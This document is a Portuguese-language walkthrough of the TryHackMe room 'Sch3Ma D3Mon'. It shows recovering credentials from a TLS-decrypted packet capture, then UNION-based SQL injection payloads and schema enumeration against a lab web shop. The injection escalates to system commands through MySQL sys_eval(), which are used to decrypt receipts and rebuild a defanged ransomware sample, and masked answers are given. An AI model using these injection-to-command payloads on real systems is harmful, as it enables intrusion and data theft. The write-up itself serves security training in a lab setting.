# Sch3Ma D3Mon

Sala: [TryHack3M: Sch3Ma D3Mon](https://tryhackme.com/room/sch3mad3mon)

## 1. Recuperar o acesso ao mercado

Inicie a **Lab Machine** e baixe o arquivo de captura da tarefa 1. Extraia o ZIP. Ele contém um PCAPNG e um arquivo de chaves TLS (`ssl-key.log`). Com o Wireshark, configure **Edit > Preferences > Protocols > TLS > (Pre)-Master-Secret log filename** para apontar ao arquivo de chaves. O mesmo pode ser feito pelo terminal:

```bash
tshark -r mayh3Mmarket.pcapng \
  -o tls.keylog_file:./ssl-key.log \
  -Y 'http.request.method == "POST"' \
  -T fields -e frame.number -e http.request.uri
```

Inspecione os quadros de login com `-V` ou siga o fluxo HTTP/TLS no Wireshark. O corpo da requisição contém `uid` e `password`. Esses são os valores pedidos nas duas primeiras perguntas. A senha é um dado da conta laboratorial; use os valores extraídos da sua própria captura.

## 2. Identificar o banco e localizar uma página oculta

Após responder às perguntas conceituais de SGBD, CRUD e SQL com base na tarefa 2, use as credenciais obtidas para entrar em `http://<IP_DA_SALA>:8000/login.php?msg=1`. No formulário de busca de produtos, teste uma aspa simples. A resposta denuncia a consulta SQL vulnerável. Determine o número de colunas com `ORDER BY` ou com uma sequência `UNION SELECT`; nesta instância, são cinco colunas:

```text
' UNION SELECT 1,2,3,4,5 -- //
```

O formulário envia o valor no campo `searchitem` para `searchproducts.php`. Liste as tabelas do banco atual e seus campos usando `information_schema`, exibindo os resultados em uma das colunas refletidas na página:

```sql
' UNION SELECT 1,table_name,3,4,5
  FROM information_schema.tables
  WHERE table_schema=database() -- //
```

Investigue a tabela de produtos que não aparecem na listagem normal. Seu registro revela o nome de uma segunda página de busca. Abra essa página antes de continuar.

## 3. Passar de SQL para comandos do sistema

A página oculta recebe o parâmetro `user` por GET e também é vulnerável a `UNION SELECT` de cinco colunas. O banco MySQL disponibiliza a função `sys_eval()`, capaz de retornar a saída de um comando do sistema. Primeiro faça um teste inofensivo:

```text
<USUARIO_SUSPEITO>' UNION SELECT 1,sys_eval('pwd'),3,4,5 -- //
```

Substitua `<USUARIO_SUSPEITO>` pelo nome extraído da captura, envie o payload codificado na URL como valor de `user` e leia a segunda coluna renderizada. Para os próximos comandos, use `hex()` do Python para representar comandos que tenham aspas, barras ou outros caracteres especiais:

```python
comando = "id"
expressao = f"sys_eval(0x{comando.encode().hex()})"
usuario = input("Usuário identificado no PCAP: ")
payload = f"{usuario}' UNION SELECT 1,{expressao},3,4,5 -- //"
```

## 4. Descobrir o malware mais vendido

Enumere os campos da tabela de transações. Consulte número, endereço Bitcoin do remetente e valor; ordene pelo valor para localizar a venda mais alta:

```sql
' UNION SELECT 1,transaction_number,3,bcoin_sender_address,transaction_ammount
  FROM transactions ORDER BY transaction_ammount DESC -- //
```

Os recibos cifrados estão em `/home/receipts/<NUMERO>.txt.gpg`. O endereço do remetente correspondente é a senha GPG do recibo. Execute a decifragem pelo `sys_eval()` da página oculta, substituindo o número e o endereço pelos valores da linha escolhida:

```bash
gpg --batch --yes --pinentry-mode loopback \
  --passphrase '<ENDERECO_DO_REMETENTE>' \
  --decrypt /home/receipts/<NUMERO>.txt.gpg 2>/dev/null
```

O recibo da transação mais alta informa o caminho do malware. Confirme-o com `ls -la` antes de responder.

## 5. Desarmar e compilar

No diretório do malware, leia `readme.txt`, `config.ini`, `build.sh` e o arquivo fonte. O código revela a linguagem e a extensão adicionada a arquivos cifrados. A nota do autor explica que `debug=true` impede o comportamento destrutivo. Verifique o caminho e as permissões antes de escrever:

```bash
ls -la /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>
cat /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>/readme.txt
cat /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>/config.ini
```

Use o acesso por `sys_eval()` para alterar **somente** o arquivo `config.ini` da Lab Machine. Depois execute `build.sh` no diretório da amostra e leia toda a saída. A mensagem `Build done.` é seguida da flag. Não execute a amostra cifradora fora do laboratório.

```bash
cd /home/products/malware/4sale/<DIRETORIO_DA_AMOSTRA>
printf 'debug=true' > config.ini
./build.sh 2>&1 | tail -12
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the suspect’s username? | `lan...` |
| 1 | 2 | What is the suspect’s password? | `hrp...` |
| 1 | 3 | What does RDBMS stand for? | `Rel...` |
| 1 | 4 | What does CRUD stand for? | `Cre...` |
| 1 | 5 | What does SQL stand for? | `Str...` |
| 1 | 6 | What’s the hidden path? | `os_...` |
| 1 | 7 | What is the output of `pwd` when run via an SQL injection attack? | `/va...` |
| 1 | 8 | What is the malware’s location? | `/ho...` |
| 1 | 9 | What programming language was used to develop the malware? | `n...` |
| 1 | 10 | Reading the source code, what file type is added to the end of encrypted files? | `.bo...` |
| 1 | 11 | What is the flag that appears after compiling the defanged malware? | `THM{3FD...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
